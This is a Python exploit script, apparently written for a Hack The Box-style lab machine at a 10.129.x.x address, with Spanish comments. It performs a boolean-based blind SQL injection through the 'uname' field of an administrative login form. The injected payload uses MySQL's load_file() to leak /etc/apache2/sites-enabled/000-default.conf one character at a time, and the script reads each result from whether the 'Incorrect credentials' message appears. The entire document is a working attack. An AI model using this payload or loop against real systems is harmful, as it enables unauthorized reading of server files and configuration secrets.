#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.175/administrative"
characters = " " + string.ascii_lowercase + string.digits + "-_:/\n<>!@#$%^&*()=+[]{}|;,.?~`'\"\\" + string.ascii_uppercase 

def makeRequest(line_number):

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    file = ""

    p2 = log.progress("/etc/apache2/sites-enabled/000-default.conf: ")

    for position in range(1, 10000):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring((select substring_index((substring_index(load_file('/etc/apache2/sites-enabled/000-default.conf'), 0x0a, %d)), 0x0a, -1)), %d, 1))='%s'#" % (line_number, position, character),
                'password' : "test"

            }

            p1.status("Position %d, Character %s" % (position, character))

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                file += character
                p2.status(file)
                break

if __name__ == '__main__':
    if len(sys.argv) < 2:
        print("\n\n[!] Uso: python3 sqli.py <número_de_línea>\n")
        sys.exit(1)

    try:
        line_number = int(sys.argv[1])
    except ValueError:
        print("\n\n[!] El número de línea debe ser un entero\n")
        sys.exit(1)

    makeRequest(line_number)

